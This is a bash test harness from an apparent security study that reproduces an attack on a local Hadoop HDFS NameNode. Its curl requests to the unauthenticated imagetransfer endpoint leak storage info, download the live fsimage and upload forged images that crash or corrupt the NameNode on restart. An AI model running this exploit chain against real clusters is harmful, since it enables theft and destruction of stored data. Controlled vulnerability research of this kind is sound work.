#!/bin/bash
# U34 one run on pc85 (design §2.6 steps 1-8, arms §2.8). Env:
#   RUN ARM HEAP(2g|8g|def) DIST(base|i1|i2) PAY(none|T|CS|CW|HS|CM|NPE) NSTARTS(3) RECOV(0|1) DNSTOP(0|1) BADSI(0|1)
# Exit codes: 0 done; 2 run dir exists; 3 baseline failed; 5 aborted before P3 (L1 rule); 6 O6 (purge deleted something).
set -u
source /mydata/jingsong-oom/U34/harness/lib.sh
RUN=${RUN:?}; ARM=${ARM:?}; HEAP=${HEAP:-2g}; DIST=${DIST:-base}; PAY=${PAY:-T}; NSTARTS=${NSTARTS:-3}
RECOV=${RECOV:-0}; DNSTOP=${DNSTOP:-0}; BADSI=${BADSI:-0}
RR=$BASE/runs/$RUN
[ -e "$RR" ] && { echo "run dir $RR exists"; exit 2; }
mkdir -p $RR/atk; LOGF=$RR/run.log
KEEPSHA=$(cat $G/keep.sha256); GTX=$(cat $G/G.txt)
# step 1: restore (plain cp -r: fresh mtimes)
cp -r $G/name $G/data $RR/
setup_env $RR $DIST
log "RUN=$RUN ARM=$ARM HEAP=$HEAP DIST=$DIST PAY=$PAY NSTARTS=$NSTARTS RECOV=$RECOV DNSTOP=$DNSTOP BADSI=$BADSI golden G=$GTX keep=${KEEPSHA:0:12}"
sha256sum $HD/share/hadoop/hdfs/hadoop-hdfs-3.4.2.jar | cut -c1-16 > $R/jars.sha; log "hdfs jar $(cat $R/jars.sha)"
# step 2: baseline start s0
nn_start $R/s0 $HEAP; nn_wait $R/s0 180
log "s0 baseline: $OUT after $(( $(date +%s%3N) - $(cat $R/s0/start) )) ms; $(grep -m1 -o 'Loaded image for txid [0-9]*' $R/s0/nn.out); $(grep -o 'MaxHeapSize=[0-9]*' $R/s0/nn.out | head -1); nofile $(grep 'open files' $R/s0/limits.txt | awk '{print $4"/"$5}')"
if [ $OUT != ready ]; then log "BASELINE FAILED ($OUT)"; nn_stop $R/s0; exit 3; fi
( for k in hadoop.security.authentication dfs.http.policy dfs.namenode.http-address dfs.namenode.checkpoint.period dfs.namenode.checkpoint.txns \
    dfs.namenode.num.checkpoints.retained dfs.namenode.num.extra.edits.retained dfs.namenode.max.extra.edits.segments.retained \
    dfs.image.transfer.bandwidthPerSec io.file.buffer.size dfs.image.compress dfs.image.parallel.load dfs.namenode.recent.image.check.enabled \
    dfs.ha.namenodes.hdfs dfs.namenode.secondary.http-address dfs.namenode.name.dir dfs.replication; do
    echo "$k=$(hdfs getconf -confKey $k 2>/dev/null)"; done > $R/getconf.txt ) &
GCPID=$!
dn_start; wait_live_dn && log "1 live DN" || log "WARNING: no live DN after 120 s"
probe_start; TP0=$(date +%s%3N); sleep 60; TP1=$(date +%s%3N)
log "baseline probe $(probe_stats $TP0 $TP1)"
wait $GCPID
listing $R/L1.txt
NIMG=$(grep -cE '/fsimage_[0-9]+ ' $R/L1.txt); NINP=$(grep -c 'edits_inprogress_' $R/L1.txt)
log "L1: $NIMG image(s), $NINP in-progress segment(s), $(tail -1 $R/L1.txt)"
# step 3: attacker (curl, no Hadoop client, no user name) against the FQDN
A=$R/atk; CT=(-H 'Content-Type: application/octet-stream' -H 'Content-Transfer-Encoding: binary')
alog() { echo "$(date +%s%3N) $*" >> $A/attack.log; }
alog "P1 PUT $U/imagetransfer?txid=1&storageInfo=-1:0:0:x&File-Length=1 (empty body)"
curl -sS -D $A/p1.hdr -o $A/p1.body -X PUT "${CT[@]}" --data-binary '' "$U/imagetransfer?txid=1&storageInfo=-1:0:0:x&File-Length=1" 2>>$A/attack.log
alog "P1 status: $(head -1 $A/p1.hdr | tr -d '\r')"
SI=$(head -1 $A/p1.hdr | tr -d '\r' | sed -n 's/.*This namenode has storage info \([^ ]*\) but the secondary expected.*/\1/p'); SISRC=phrase
[ -z "$SI" ] && { SI=$(grep -o 'This namenode has storage info [^ ]*' $A/p1.body | head -1 | awk '{print $NF}'); SISRC=body; }
alog "SI=$SI (from $SISRC)"; log "P1: $(head -1 $A/p1.hdr | tr -d '\r' | cut -c1-160) -> SI=$SI ($SISRC)"
[ -z "$SI" ] && { log "NO SI DISCLOSED (O-row R0); stopping run"; probe_stop; dn_stop; nn_stop $R/s0; exit 4; }
alog "P2 PUT $U/imagetransfer?txid=1&storageInfo=$SI&File-Length=1 (empty body)"
curl -sS -D $A/p2.hdr -o $A/p2.body -X PUT "${CT[@]}" --data-binary '' "$U/imagetransfer?txid=1&storageInfo=$SI&File-Length=1" 2>>$A/attack.log
P2S=$(head -1 $A/p2.hdr | tr -d '\r'); alog "P2 status: $P2S"
DELTA=$( { echo "$P2S"; cat $A/p2.body; } | grep -o 'txnid delta since previous checkpoint is -\?[0-9]*' | head -1 | awk '{print $NF}')
GD=$((1 - DELTA)); T=$((GD + 1000000)); TF=$(printf 'fsimage_%019d' $T)
alog "delta=$DELTA -> G=$GD T=$T"; log "P2: $(echo "$P2S" | cut -c1-200) -> G=$GD (golden G=$GTX) T=$T"
alog "GET $U/imagetransfer?getimage=1&txid=latest"
curl -sS -D $A/get.hdr -o $A/real.img "$U/imagetransfer?getimage=1&txid=latest" 2>>$A/attack.log
GF=$(printf 'fsimage_%019d' $GD)
RS=$(sha256sum $A/real.img | cut -c1-64); NS=$(sha256sum $R/name/current/$GF 2>/dev/null | cut -c1-64)
alog "GET status: $(head -1 $A/get.hdr | tr -d '\r'); real.img $(stat -c %s $A/real.img) B sha256 $RS; name dir $GF sha256 $NS"
log "GET: $(head -1 $A/get.hdr | tr -d '\r') $(stat -c %s $A/real.img) B; $( [ "$RS" = "$NS" ] && echo "= $GF byte-identical" || echo "DIFFERS from $GF")"
if [ $PAY = none ]; then   # R0: no PUT
  sleep 5; listing $R/L2.txt; log "R0 listing unchanged: $(diff -q $R/L1.txt $R/L2.txt >/dev/null && echo yes || echo NO)"
  probe_stop; dn_stop; nn_stop $R/s0; dumps $R/s0 0
  log "R0 done; probe overall $(probe_stats 0 9999999999999)"; rm -rf $R/name $R/data $R/tmp $A/real.img
  log "leftover $(no_hadoop_left | wc -l)"; exit 0
fi
cd $A
case $PAY in
  T)   python3 -I $HN/mkimage.py forged pay.img --txid $T --ns-from real.img ;;
  CS)  python3 -I $HN/mkimage.py forged pay.img --txid $T --ns-from real.img --keys 0 ;;
  HS)  python3 -I $HN/mkimage.py forged pay.img --txid $T --ns-from real.img --keys 1073741823 ;;
  CM)  python3 -I $HN/mkimage.py forged pay.img --txid $T --ns-from real.img --site cm ;;
  NPE) python3 -I $HN/mkimage.py forged pay.img --txid $T --ns-from real.img --no-inode ;;
  CW)  python3 -I $HN/mkimage.py rebase pay.img --txid $T --src real.img ;;
esac >> $A/attack.log 2>&1
cd - > /dev/null
PB=$(stat -c %s $A/pay.img); PMD5=$(md5sum $A/pay.img | cut -c1-32); PSHA=$(sha256sum $A/pay.img | cut -c1-64)
ICP=$HN/classes:$(hadoop classpath)
java -cp $ICP ImgCheck $A/pay.img > $A/imgcheck-payload.txt 2>&1
alog "payload $PAY: $PB B md5 $PMD5 sha256 $PSHA"; log "payload $PAY $PB B sha256 ${PSHA:0:16}; ImgCheck: $(grep -E 'SECRET_MANAGER|CACHE_MANAGER' $A/imgcheck-payload.txt | cut -c1-160)"
# purge pre-registration / abort rule (design §2.6 step 3)
if [ "$NIMG" -ne 1 ] || [ "$NINP" -gt 1 ]; then log "ABORT before P3: L1 has $NIMG images, $NINP in-progress segments (invalid run, nothing uploaded)"; probe_stop; dn_stop; nn_stop $R/s0; exit 5; fi
log "purge pre-registration: retained {T=$T, G=$GD}; purgeLogsFrom=max(0,$GD+1-1000000)=0; predicted deleted: nothing"
SI3=$SI; [ $BADSI = 1 ] && SI3="${SI%?}$( [ "${SI: -1}" = x ] && echo y || echo x)"
alog "P3 PUT $U/imagetransfer?txid=$T&storageInfo=$SI3&File-Length=$PB&imageFile=IMAGE X-MD5-Digest: $PMD5 body pay.img"
curl -sS -D $A/p3.hdr -o $A/p3.body -X PUT "${CT[@]}" -H "X-MD5-Digest: $PMD5" --data-binary @$A/pay.img \
  "$U/imagetransfer?txid=$T&storageInfo=$SI3&File-Length=$PB&imageFile=IMAGE" 2>>$A/attack.log
P3S=$(grep -E '^HTTP/' $A/p3.hdr | tail -1 | tr -d '\r'); alog "P3 status: $P3S; body $(stat -c %s $A/p3.body) B"
log "P3 ($( [ $BADSI = 1 ] && echo "wrong SI $SI3" || echo "SI")): $(echo "$P3S" | cut -c1-220)"
sleep 2
# step 4: after the upload
listing $R/L2.txt
NEW=$(diff <(grep -v edits_inprogress $R/L1.txt) <(grep -v edits_inprogress $R/L2.txt) | grep '^>' | sed 's/^> //')
GONE=$(diff <(grep -v edits_inprogress $R/L1.txt) <(grep -v edits_inprogress $R/L2.txt) | grep '^<' | sed 's/^< //')
log "L2 vs L1: added [$(echo "$NEW" | awk '{print $1, $3}' | cut -c1-110 | tr '\n' ';')] removed/changed [$(echo "$GONE" | tr '\n' ';')]"
NNOUT0=$R/s0/nn.out
grep -E 'Downloaded file fsimage|Going to retain|Purging logs older|Purging old image|Rejecting a fsimage|PutImage failed|storage info' $NNOUT0 > $R/s0-upload-lines.txt
log "NN log: $(cut -c1-250 $R/s0-upload-lines.txt | tail -4 | tr '\n' '|')"
if [ -n "$GONE" ]; then log "O6: the upload removed or changed files: $GONE — STOP"; touch $BASE/STOP-O6; probe_stop; dn_stop; nn_stop $R/s0; exit 6; fi
INST=0; [ -e $R/name/current/$TF ] && INST=1
if [ $INST = 1 ]; then
  java -cp $ICP ImgCheck $R/name/current/$TF > $A/imgcheck-installed.txt 2>&1
  log "installed $TF: $(stat -c %s $R/name/current/$TF) B sha256 $( [ "$(sha256sum $R/name/current/$TF | cut -c1-64)" = "$PSHA" ] && echo '= payload' || echo DIFFERS); md5 file: $(cat $R/name/current/$TF.md5 2>/dev/null); ckpt files: $(ls $R/name/current | grep -c ckpt)"
else log "not installed ($TF absent); ckpt files: $(ls $R/name/current | grep -c ckpt)"; fi
TH0=$(date +%s%3N); sleep 60; TH1=$(date +%s%3N)
log "hold 60 s: NN alive $( [ -e $R/s0/exit ] && echo NO || echo yes), probe $(probe_stats $TH0 $TH1)"
# step 5: operator restart
nn_stop $R/s0; log "s0 stopped: $(cat $R/s0/exit)"; dumps $R/s0 0
[ $DNSTOP = 1 ] && { dn_stop; log "DN stopped (CS: not restarted)"; }
# step 6: starts s1..sN
for k in $(seq 1 $NSTARTS); do
  sleep 10; S=$R/s$k
  nn_start $S $HEAP; nn_wait $S 300
  dt=$(( $(date +%s%3N) - $(cat $S/start) ))
  if [ $OUT = ready ]; then
    case $PAY in
      CS) log "s$k READY after $dt ms; ls /: $(grep -c '^[d-]' $S/ls-root.txt) entries" ;;
      *)  for i in $(seq 60); do s=$(catsha); [ "$s" = "$KEEPSHA" ] && break; sleep 2; done
          hdfs fsck / > $S/fsck.txt 2>&1
          log "s$k READY after $dt ms; keep.bin $( [ "$s" = "$KEEPSHA" ] && echo match || echo "MISMATCH ${s:0:12}"); fsck $(grep -E 'Status:|Total blocks' $S/fsck.txt | tr -s ' \n' ' ')" ;;
    esac
    nn_stop $S
  elif [ $OUT = timeout ]; then log "s$k TIMEOUT (alive at 300 s; O7)"; nn_stop $S; fi
  log "s$k: $OUT, exit $(cat $S/exit 2>/dev/null); $(grep -o 'MaxHeapSize=[0-9]*' $S/nn.out | head -1); planning: $(grep -o 'Planning to load image: FSImageFile(file=[^,]*' $S/nn.out | sed 's/.*current.//' | tr '\n' ' '); loaded: $(grep -m1 -o 'Loaded image for txid [0-9]*' $S/nn.out); failed-load lines $(grep -c 'Failed to load image from' $S/nn.out); first error: $(grep -m1 -E '^(java|org)\.[A-Za-z0-9.$]*(Error|Exception)' $S/nn.out | cut -c1-200); exiting: $(grep -m1 -o 'Exiting with status [0-9]*' $S/nn.out)"
  listing $S/listing-after.txt
  dumps $S $( [ $k = 1 ] && echo 1 || echo 0 )
done
# step 7: recovery
if [ $RECOV = 1 ] && [ -e $R/name/current/$TF ]; then
  rm $R/name/current/$TF $R/name/current/$TF.md5; sleep 5
  S=$R/s-rec; nn_start $S $HEAP; nn_wait $S 180
  if [ $OUT = ready ]; then
    for i in $(seq 60); do s=$(catsha); [ "$s" = "$KEEPSHA" ] && break; sleep 2; done
    hdfs fsck / > $S/fsck.txt 2>&1
    log "recovery: READY after $(( $(date +%s%3N) - $(cat $S/start) )) ms; $(grep -m1 -o 'Loaded image for txid [0-9]*' $S/nn.out); keep.bin $( [ "$s" = "$KEEPSHA" ] && echo match || echo MISMATCH); fsck $(grep -E 'Status:|Total blocks' $S/fsck.txt | tr -s ' \n' ' ')"
    nn_stop $S
  else log "recovery: $OUT (FAILED)"; nn_stop $S; fi
  listing $S/listing-after.txt; dumps $S 0
fi
# step 8: stop and trim
probe_stop; dn_stop; sleep 2
log "probe overall $(probe_stats 0 9999999999999); leftover Hadoop JVMs: $(no_hadoop_left | wc -l)"
rm -rf $R/name $R/data $R/tmp $A/real.img; [ $PAY = CW ] && rm -f $A/pay.img
log "run done"
